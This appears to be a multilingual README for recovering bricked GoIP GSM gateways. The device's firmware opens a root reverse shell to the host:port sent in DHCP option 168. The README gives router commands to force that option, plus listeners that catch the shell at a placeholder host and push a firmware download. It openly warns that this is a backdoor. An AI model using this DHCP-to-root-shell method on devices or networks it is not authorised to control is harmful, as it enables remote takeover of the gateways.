# GoIP remote recovery via DHCP reverse shell (`rvsh`)

Remotely recover a **bricked / boot-looping Hybertone/DBLTek GoIP GSM gateway**
(old `GS-4.01` branch, also `GST1610`) **without a serial console**, using a
reverse-shell feature that already exists in the stock firmware and is triggered
by a single DHCP option. Then reflash a known-good firmware over HTTP.

> ⚠️ **Security warning.** The mechanism below (DHCP option **168** → root reverse
> shell on every boot) is effectively a **backdoor**: anyone who controls or spoofs
> DHCP on the gateway's network gets a root shell on the device. Enable it **only
> temporarily for recovery**, on a network you control, and **remove it afterwards**.
> Keep such gateways in an isolated VLAN.

**Languages:** [English](#english) · [Русский](#русский) · [Українська](#українська) · [Polski](#polski)

---

## English

### How it works

The stock firmware runs BusyBox `udhcpc`. Its bound handler
(`/etc/udhcpc/default.bound`) contains:

```sh
if [ -n "$cmdsvr" ]; then
    setsyscfg CMD_SVR="$cmdsvr"
    rvsh $cmdsvr
fi
```

- `cmdsvr` is a **custom DHCP option, code 168** (declared in the device's
  `/etc/dhcp.options` as `cmdsvr 168 string`).
- `rvsh` is a reverse-shell applet of the vendor shell: it does
  `connect_to_host("host:port")`, `dup2()`s the socket onto stdin/stdout and runs
  an interactive shell over the TCP connection — **a plain reverse shell, no extra
  framing** (the `ISH/*` handshake belongs to a different applet, `ish`).
- This handler runs in the **base system**, which contains `/bin/update` and
  `/sbin/up`, so you can reflash **even when the main application partition
  (`/usr`) is broken** and the web UI / telnet never come up.

So: feed the device DHCP option 168 = `your_host:port`, catch the reverse shell,
and tell it to flash.

### Requirements

- A host on the **same LAN** as the gateway.
- Control of the **DHCP server** that serves the gateway (MikroTik example below).
- A known-good firmware `.pkg` served over **HTTP** (the device's `update`
  supports http/ftp/tftp).

### Steps

**1. Serve the firmware over HTTP** (unprivileged port is fine):

```sh
mkdir fwsrv && cp GS-4.01-102.pkg fwsrv/
cd fwsrv && python3 -m http.server 8080 --bind 0.0.0.0
```

**2. Start the reverse-shell listener** ([`recover_listener.py`](recover_listener.py)).
On connect it sends the recovery command, streams the output and exits on EOF:

```sh
python3 recover_listener.py 17000 "update http://YOUR_HOST:8080/GS-4.01-102.pkg" rvsh.log
```

Quick `netcat` alternative:

```sh
{ sleep 2; echo "update http://YOUR_HOST:8080/GS-4.01-102.pkg"; cat; } | nc -lp 17000
```

**3. Make the DHCP server send option 168 = `YOUR_HOST:17000`.**
The device does **not** request this option, so it must be sent **forced**.
MikroTik RouterOS (v7.1rc5+ for `force=yes`):

```rsc
/ip dhcp-server option add name=cmdsvr code=168 value="'YOUR_HOST:17000'"
/ip dhcp-server option set [find name=cmdsvr] force=yes
/ip dhcp-server lease add address=GW_IP mac-address=GW_MAC server=YOUR_DHCP dhcp-option=cmdsvr
```

(If a dynamic lease already exists: `make-static [find mac-address=GW_MAC]`, then
`set [find mac-address=GW_MAC] dhcp-option=cmdsvr`.)

**4. Wait for the device to renew/boot.** On the next DHCP bind it runs
`rvsh YOUR_HOST:17000`, connects back, the listener sends `update ...`, the device
downloads the `.pkg`, writes the flash partitions and reboots.

**5. Clean up (remove the backdoor):**

```rsc
/ip dhcp-server option set [find name=cmdsvr] force=no
/ip dhcp-server lease remove [find mac-address=GW_MAC]
/ip dhcp-server option remove [find name=cmdsvr]
```

### Interactive shell

For a live shell (type commands, see output) instead of a one-shot command, run
[`rvsh_shell.py`](rvsh_shell.py) **in your own terminal** (it needs a real TTY;
it cannot be run in the background):

```sh
python3 rvsh_shell.py 17000            # wait, then interactive shell on connect
python3 rvsh_shell.py 17000 --loop     # re-accept after each reboot
python3 rvsh_shell.py 17000 --cmd "cat /etc/VERSION"   # auto-command, then interactive
```

While DHCP option 168 is still set, the device opens this shell on every DHCP
bind. Exit with Ctrl-D. It is line-based: type a command and press Enter.

### Verify

Check that `force=yes` reached the client with a capture of the DHCP ACK
(`/tool sniffer` or `tcpdump`); you should see option 168 with the ASCII value,
then a TCP `SYN` from the gateway to your listener on port 17000.

### Notes

- Verified on firmware `GS-4.01-102` (uClinux, Linux 2.4.27, ARM).
- The reverse shell dies when the device reboots after `update` — expected.
- If nothing connects after a couple of DHCP cycles, option 168 is not reaching
  the client: confirm `force=yes` and that the option value decodes to the plain
  string `host:port`. A serial console (`ttyS0`, root shell, no login) is the
  fallback.

---

## Русский

### Как это работает

Штатная прошивка использует BusyBox `udhcpc`. Его обработчик привязки аренды
(`/etc/udhcpc/default.bound`) содержит:

```sh
if [ -n "$cmdsvr" ]; then
    setsyscfg CMD_SVR="$cmdsvr"
    rvsh $cmdsvr
fi
```

- `cmdsvr` — **кастомная DHCP-опция, код 168** (объявлена в `/etc/dhcp.options`
  устройства как `cmdsvr 168 string`).
- `rvsh` — апплет обратного shell вендорского шелла: делает
  `connect_to_host("host:port")`, через `dup2()` вешает сокет на stdin/stdout и
  запускает интерактивный shell поверх TCP — **обычный reverse shell, без лишних
  обёрток** (рукопожатие `ISH/*` относится к другому апплету — `ish`).
- Обработчик выполняется в **базовой системе**, где есть `/bin/update` и
  `/sbin/up`, поэтому перешить можно **даже при сломанном прикладном разделе
  (`/usr`)**, когда веб-интерфейс и telnet не поднимаются.

Итог: выдать устройству DHCP-опцию 168 = `ваш_хост:порт`, поймать обратный shell
и дать команду на перешивку.

### Что нужно

- Хост в **той же LAN**, что и шлюз.
- Контроль над **DHCP-сервером**, который обслуживает шлюз (пример для MikroTik).
- Заведомо рабочая прошивка `.pkg`, отдаваемая по **HTTP** (`update` на устройстве
  поддерживает http/ftp/tftp).

### Шаги

**1. Поднять HTTP с прошивкой** (непривилегированный порт подходит):

```sh
mkdir fwsrv && cp GS-4.01-102.pkg fwsrv/
cd fwsrv && python3 -m http.server 8080 --bind 0.0.0.0
```

**2. Запустить приёмник обратного shell** ([`recover_listener.py`](recover_listener.py)).
При подключении он сам шлёт команду восстановления, стримит вывод и выходит по EOF:

```sh
python3 recover_listener.py 17000 "update http://ВАШ_ХОСТ:8080/GS-4.01-102.pkg" rvsh.log
```

Быстрая альтернатива через `netcat`:

```sh
{ sleep 2; echo "update http://ВАШ_ХОСТ:8080/GS-4.01-102.pkg"; cat; } | nc -lp 17000
```

**3. Заставить DHCP слать опцию 168 = `ВАШ_ХОСТ:17000`.**
Устройство эту опцию **не запрашивает**, поэтому слать её нужно **принудительно**.
MikroTik RouterOS (для `force=yes` нужна v7.1rc5+):

```rsc
/ip dhcp-server option add name=cmdsvr code=168 value="'ВАШ_ХОСТ:17000'"
/ip dhcp-server option set [find name=cmdsvr] force=yes
/ip dhcp-server lease add address=GW_IP mac-address=GW_MAC server=ВАШ_DHCP dhcp-option=cmdsvr
```

(Если динамическая аренда уже есть: `make-static [find mac-address=GW_MAC]`, затем
`set [find mac-address=GW_MAC] dhcp-option=cmdsvr`.)

**4. Дождаться продления аренды/ребута.** На ближайшей выдаче аренды устройство
выполнит `rvsh ВАШ_ХОСТ:17000`, подключится обратно, приёмник отправит `update ...`,
устройство скачает `.pkg`, запишет разделы флеша и перезагрузится.

**5. Убрать за собой (снять бэкдор):**

```rsc
/ip dhcp-server option set [find name=cmdsvr] force=no
/ip dhcp-server lease remove [find mac-address=GW_MAC]
/ip dhcp-server option remove [find name=cmdsvr]
```

### Интерактивный shell

Чтобы получить живой shell (вводить команды и видеть вывод) вместо одной команды,
запусти [`rvsh_shell.py`](rvsh_shell.py) **в своём терминале** (нужен живой TTY,
в фоне работать не будет):

```sh
python3 rvsh_shell.py 17000            # ждать и дать интерактивный shell
python3 rvsh_shell.py 17000 --loop     # снова принимать после каждого ребута
python3 rvsh_shell.py 17000 --cmd "cat /etc/VERSION"   # авто-команда, затем интерактив
```

Пока опция 168 стоит, устройство открывает этот shell на каждой выдаче DHCP.
Выход — Ctrl-D. Режим построчный: ввёл команду, нажал Enter.

### Проверка

Убедиться, что опция дошла до клиента, можно по дампу DHCP-ACK (`/tool sniffer`
или `tcpdump`): в нём должна быть опция 168 с ASCII-значением, а затем TCP-`SYN`
от шлюза на ваш порт 17000.

### Примечания

- Проверено на прошивке `GS-4.01-102` (uClinux, Linux 2.4.27, ARM).
- Обратный shell закрывается, когда устройство ребутится после `update` — это норма.
- Если после пары циклов DHCP никто не подключился — опция 168 не доходит до
  клиента: проверьте `force=yes` и что значение декодируется в простую строку
  `host:port`. Запасной путь — serial-консоль (`ttyS0`, root без логина).

---

## Українська

### Як це працює

Штатна прошивка використовує BusyBox `udhcpc`. Його обробник прив'язки оренди
(`/etc/udhcpc/default.bound`) містить:

```sh
if [ -n "$cmdsvr" ]; then
    setsyscfg CMD_SVR="$cmdsvr"
    rvsh $cmdsvr
fi
```

- `cmdsvr` — **власна DHCP-опція, код 168** (оголошена в `/etc/dhcp.options`
  пристрою як `cmdsvr 168 string`).
- `rvsh` — аплет зворотного shell вендорської оболонки: виконує
  `connect_to_host("host:port")`, через `dup2()` під'єднує сокет до stdin/stdout і
  запускає інтерактивний shell поверх TCP — **звичайний reverse shell, без зайвих
  обгорток** (рукостискання `ISH/*` належить іншому аплету — `ish`).
- Обробник працює в **базовій системі**, де є `/bin/update` та `/sbin/up`, тож
  перепрошити можна **навіть зі зламаним прикладним розділом (`/usr`)**, коли
  вебінтерфейс і telnet не піднімаються.

Отже: видати пристрою DHCP-опцію 168 = `ваш_хост:порт`, упіймати зворотний shell і
дати команду на перепрошивку.

### Що потрібно

- Хост у **тій самій LAN**, що й шлюз.
- Контроль над **DHCP-сервером**, який обслуговує шлюз (приклад для MikroTik).
- Завідомо робоча прошивка `.pkg`, що віддається по **HTTP** (`update` на пристрої
  підтримує http/ftp/tftp).

### Кроки

**1. Підняти HTTP з прошивкою** (непривілейований порт підходить):

```sh
mkdir fwsrv && cp GS-4.01-102.pkg fwsrv/
cd fwsrv && python3 -m http.server 8080 --bind 0.0.0.0
```

**2. Запустити приймач зворотного shell** ([`recover_listener.py`](recover_listener.py)).
Під час підключення він сам надсилає команду відновлення, стрімить вивід і виходить по EOF:

```sh
python3 recover_listener.py 17000 "update http://ВАШ_ХОСТ:8080/GS-4.01-102.pkg" rvsh.log
```

Швидка альтернатива через `netcat`:

```sh
{ sleep 2; echo "update http://ВАШ_ХОСТ:8080/GS-4.01-102.pkg"; cat; } | nc -lp 17000
```

**3. Змусити DHCP надсилати опцію 168 = `ВАШ_ХОСТ:17000`.**
Пристрій цю опцію **не запитує**, тому надсилати її треба **примусово**.
MikroTik RouterOS (для `force=yes` потрібна v7.1rc5+):

```rsc
/ip dhcp-server option add name=cmdsvr code=168 value="'ВАШ_ХОСТ:17000'"
/ip dhcp-server option set [find name=cmdsvr] force=yes
/ip dhcp-server lease add address=GW_IP mac-address=GW_MAC server=ВАШ_DHCP dhcp-option=cmdsvr
```

(Якщо динамічна оренда вже існує: `make-static [find mac-address=GW_MAC]`, потім
`set [find mac-address=GW_MAC] dhcp-option=cmdsvr`.)

**4. Дочекатися продовження оренди/ребута.** На найближчій видачі оренди пристрій
виконає `rvsh ВАШ_ХОСТ:17000`, під'єднається назад, приймач надішле `update ...`,
пристрій завантажить `.pkg`, запише розділи флешу й перезавантажиться.

**5. Прибрати за собою (зняти бекдор):**

```rsc
/ip dhcp-server option set [find name=cmdsvr] force=no
/ip dhcp-server lease remove [find mac-address=GW_MAC]
/ip dhcp-server option remove [find name=cmdsvr]
```

### Інтерактивний shell

Щоб отримати живий shell (вводити команди й бачити вивід) замість однієї команди,
запусти [`rvsh_shell.py`](rvsh_shell.py) **у своєму терміналі** (потрібен живий TTY,
у фоні не працюватиме):

```sh
python3 rvsh_shell.py 17000            # чекати і дати інтерактивний shell
python3 rvsh_shell.py 17000 --loop     # знову приймати після кожного ребута
python3 rvsh_shell.py 17000 --cmd "cat /etc/VERSION"   # авто-команда, потім інтерактив
```

Поки опція 168 встановлена, пристрій відкриває цей shell на кожній видачі DHCP.
Вихід — Ctrl-D. Режим порядковий: ввів команду, натиснув Enter.

### Перевірка

Переконатися, що опція дійшла до клієнта, можна за дампом DHCP-ACK (`/tool sniffer`
або `tcpdump`): у ньому має бути опція 168 з ASCII-значенням, а потім TCP-`SYN` від
шлюзу на ваш порт 17000.

### Примітки

- Перевірено на прошивці `GS-4.01-102` (uClinux, Linux 2.4.27, ARM).
- Зворотний shell закривається, коли пристрій перезавантажується після `update` — це норма.
- Якщо після кількох циклів DHCP ніхто не під'єднався — опція 168 не доходить до
  клієнта: перевірте `force=yes` і те, що значення декодується в простий рядок
  `host:port`. Запасний шлях — serial-консоль (`ttyS0`, root без логіну).

---

## Polski

### Jak to działa

Fabryczny firmware używa BusyBox `udhcpc`. Jego skrypt obsługi dzierżawy
(`/etc/udhcpc/default.bound`) zawiera:

```sh
if [ -n "$cmdsvr" ]; then
    setsyscfg CMD_SVR="$cmdsvr"
    rvsh $cmdsvr
fi
```

- `cmdsvr` to **niestandardowa opcja DHCP, kod 168** (zadeklarowana w
  `/etc/dhcp.options` urządzenia jako `cmdsvr 168 string`).
- `rvsh` to aplet odwrotnej powłoki (reverse shell) firmowej powłoki: wykonuje
  `connect_to_host("host:port")`, przez `dup2()` podpina gniazdo do stdin/stdout i
  uruchamia interaktywną powłokę po TCP — **zwykły reverse shell, bez dodatkowego
  opakowania** (uzgadnianie `ISH/*` należy do innego apletu — `ish`).
- Skrypt działa w **systemie bazowym**, który zawiera `/bin/update` i `/sbin/up`,
  więc można przeflashować **nawet przy uszkodzonej partycji aplikacji (`/usr`)**,
  gdy interfejs WWW i telnet się nie podnoszą.

Czyli: podać urządzeniu opcję DHCP 168 = `twój_host:port`, przechwycić reverse
shell i wydać polecenie przeflashowania.

### Wymagania

- Host w **tej samej sieci LAN** co bramka.
- Kontrola nad **serwerem DHCP** obsługującym bramkę (przykład dla MikroTik).
- Sprawdzony firmware `.pkg` udostępniony przez **HTTP** (`update` na urządzeniu
  obsługuje http/ftp/tftp).

### Kroki

**1. Udostępnij firmware przez HTTP** (port nieuprzywilejowany wystarczy):

```sh
mkdir fwsrv && cp GS-4.01-102.pkg fwsrv/
cd fwsrv && python3 -m http.server 8080 --bind 0.0.0.0
```

**2. Uruchom nasłuch reverse shell** ([`recover_listener.py`](recover_listener.py)).
Po połączeniu sam wysyła polecenie odzyskiwania, przesyła wyjście i kończy na EOF:

```sh
python3 recover_listener.py 17000 "update http://TWÓJ_HOST:8080/GS-4.01-102.pkg" rvsh.log
```

Szybka alternatywa przez `netcat`:

```sh
{ sleep 2; echo "update http://TWÓJ_HOST:8080/GS-4.01-102.pkg"; cat; } | nc -lp 17000
```

**3. Zmuś serwer DHCP do wysłania opcji 168 = `TWÓJ_HOST:17000`.**
Urządzenie **nie żąda** tej opcji, więc trzeba ją wysłać **wymuszenie (force)**.
MikroTik RouterOS (dla `force=yes` wymagana v7.1rc5+):

```rsc
/ip dhcp-server option add name=cmdsvr code=168 value="'TWÓJ_HOST:17000'"
/ip dhcp-server option set [find name=cmdsvr] force=yes
/ip dhcp-server lease add address=GW_IP mac-address=GW_MAC server=TWÓJ_DHCP dhcp-option=cmdsvr
```

(Jeśli dynamiczna dzierżawa już istnieje: `make-static [find mac-address=GW_MAC]`,
następnie `set [find mac-address=GW_MAC] dhcp-option=cmdsvr`.)

**4. Poczekaj na odnowienie dzierżawy / restart.** Przy kolejnym przydziale
dzierżawy urządzenie wykona `rvsh TWÓJ_HOST:17000`, połączy się zwrotnie, nasłuch
wyśle `update ...`, urządzenie pobierze `.pkg`, zapisze partycje flash i uruchomi
się ponownie.

**5. Posprzątaj po sobie (usuń backdoor):**

```rsc
/ip dhcp-server option set [find name=cmdsvr] force=no
/ip dhcp-server lease remove [find mac-address=GW_MAC]
/ip dhcp-server option remove [find name=cmdsvr]
```

### Powłoka interaktywna

Aby uzyskać żywą powłokę (wpisywać polecenia i widzieć wyjście) zamiast jednego
polecenia, uruchom [`rvsh_shell.py`](rvsh_shell.py) **we własnym terminalu**
(wymaga prawdziwego TTY; nie działa w tle):

```sh
python3 rvsh_shell.py 17000            # czekaj, po połączeniu powłoka interaktywna
python3 rvsh_shell.py 17000 --loop     # ponowne przyjmowanie po każdym restarcie
python3 rvsh_shell.py 17000 --cmd "cat /etc/VERSION"   # auto-polecenie, potem interaktyw
```

Dopóki opcja 168 jest ustawiona, urządzenie otwiera tę powłokę przy każdym
przydziale DHCP. Wyjście: Ctrl-D. Tryb liniowy: wpisz polecenie i naciśnij Enter.

### Weryfikacja

Sprawdź, że opcja dotarła do klienta, przechwytując pakiet DHCP ACK
(`/tool sniffer` lub `tcpdump`): powinna w nim być opcja 168 z wartością ASCII, a
następnie TCP `SYN` od bramki do Twojego nasłuchu na porcie 17000.

### Uwagi

- Zweryfikowane na firmware `GS-4.01-102` (uClinux, Linux 2.4.27, ARM).
- Reverse shell zamyka się, gdy urządzenie restartuje po `update` — to normalne.
- Jeśli po kilku cyklach DHCP nic się nie połączy, opcja 168 nie dociera do
  klienta: sprawdź `force=yes` oraz że wartość dekoduje się do zwykłego ciągu
  `host:port`. Awaryjnie — konsola szeregowa (`ttyS0`, powłoka root bez logowania).

---

## License / Лицензия / Ліцензія / Licencja

Public-domain / CC0. Use at your own risk, only on devices and networks you own.
